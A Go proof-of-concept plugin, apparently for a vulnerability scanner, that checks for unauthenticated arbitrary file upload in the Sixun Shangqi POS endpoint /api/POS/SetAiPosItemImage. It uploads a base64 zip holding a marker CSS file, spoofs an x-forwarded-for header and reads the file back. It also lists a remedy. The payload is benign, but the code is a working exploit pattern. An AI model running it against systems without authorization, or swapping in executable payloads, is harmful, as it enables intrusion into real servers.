//go:build ignore

// @meta:Name=思迅商旗 SetAiPosItemImage 任意文件上传
// @meta:Level=critical
// @meta:Description=思迅商旗系统 /api/POS/SetAiPosItemImage 接口未做认证校验，file_data 参数接收 base64 编码的压缩包内容，服务端解压后将其中的文件原样释放到 /AiItemImage/ 目录下，可通过 Web 直接读取。
// @meta:Description+=本 POC 在内存中构造包含随机文件名 CSS 文件的 zip 包（内容含固定无害标记 ts7f3a9c2e8b1d4p6），以 JSON 方式提交 base64 压缩包后回读验证；判定依据为回读响应中出现该固定标记。
// @meta:Description+=已知限制：落盘文件为静态 CSS 无法自删除，POC 使用随机文件名降低影响，需事后由管理员清理 /AiItemImage/ 目录。
// @meta:Solution=升级到官方修复版本；对 SetAiPosItemImage 接口增加认证与压缩包内容校验，限制释放目录的文件类型，禁止直接解压任意条目到 Web 可访问目录。
// @meta:Lang=unknown
// @meta:Tags=fileupload
// @meta:Confidence=85
// @meta:TestDepth=single-domain
// @meta:DefaultLanguage=cn
// @meta:Name.en=Sixun Shangqi SetAiPosItemImage Arbitrary File Upload
// @meta:Description.en=The /api/POS/SetAiPosItemImage endpoint of Sixun Shangqi accepts an unauthenticated base64 zip payload in file_data and extracts entries into the web-readable /AiItemImage/ directory. This POC uploads an in-memory zip with a randomized CSS file containing a harmless marker and verifies retrieval.
// @meta:Solution.en=Apply the vendor patch; require authentication, validate archive contents, and block extraction of arbitrary entries into web-accessible directories.

package main

import (
	"archive/zip"
	"bytes"
	"scan"
)

// baseURL 从 Flow.URL 提取 scheme://host[:port]
func baseURL(raw string) string {
	scheme := scan.URLScheme(raw)
	hp := scan.RegexExtract(raw, "^[a-zA-Z][a-zA-Z0-9+.-]*://([^/?#]+)")
	if hp == "" {
		return ""
	}
	return scheme + "://" + hp
}

// buildZip 在内存中构造包含指定条目的 zip 压缩包
func buildZip(entryName string, content string) string {
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	w, err := zw.Create(entryName)
	if err == nil {
		w.Write([]byte(content))
	}
	zw.Close()
	return buf.String()
}

func main() {
	base := baseURL(scan.Flow.URL)
	if base == "" {
		return
	}

	marker := "ts7f3a9c2e8b1d4p6"
	cssName := "init-" + scan.RandAlpha(10) + ".css"
	cssContent := "body{width:1340px;}/* " + marker + " */"
	zipData := buildZip(cssName, cssContent)

	// 步骤1：以 JSON 提交 base64 压缩包
	jsonBody := "{\"Body\":{\"pos_id\":\"test\",\"file_data\":\"" + scan.Base64Encode(zipData) + "\",\"last_time\":\"\"}}"
	resp := scan.HTTP("POST", base+"/api/POS/SetAiPosItemImage", map[string]string{
		"Content-Type":    "application/json",
		"x-forwarded-for": "127.0.0.1",
	}, jsonBody)
	if resp.Error != "" || resp.StatusCode == 0 {
		return
	}

	// 步骤2：回读释放后的文件验证
	url2 := base + "/AiItemImage/" + cssName
	resp2 := scan.HTTP("GET", url2, nil, "")
	if resp2.Error != "" || resp2.StatusCode == 0 {
		return
	}

	if resp2.StatusCode == 200 && scan.Contains(resp2.Body, marker) {
		scan.Report(scan.VulnFinding{
			Name:     "思迅商旗 SetAiPosItemImage 任意文件上传",
			Detail:   "未认证接口接受 base64 压缩包并原样解压到 Web 可访问的 /AiItemImage/ 目录，攻击者可上传任意脚本文件（本次探针为随机名静态 CSS，无自删除能力）",
			Evidence: "回读 /AiItemImage/" + cssName + " 命中固定无害标记 " + marker,
			Level:    "critical",
			URL:      url2,
		})
	}
}
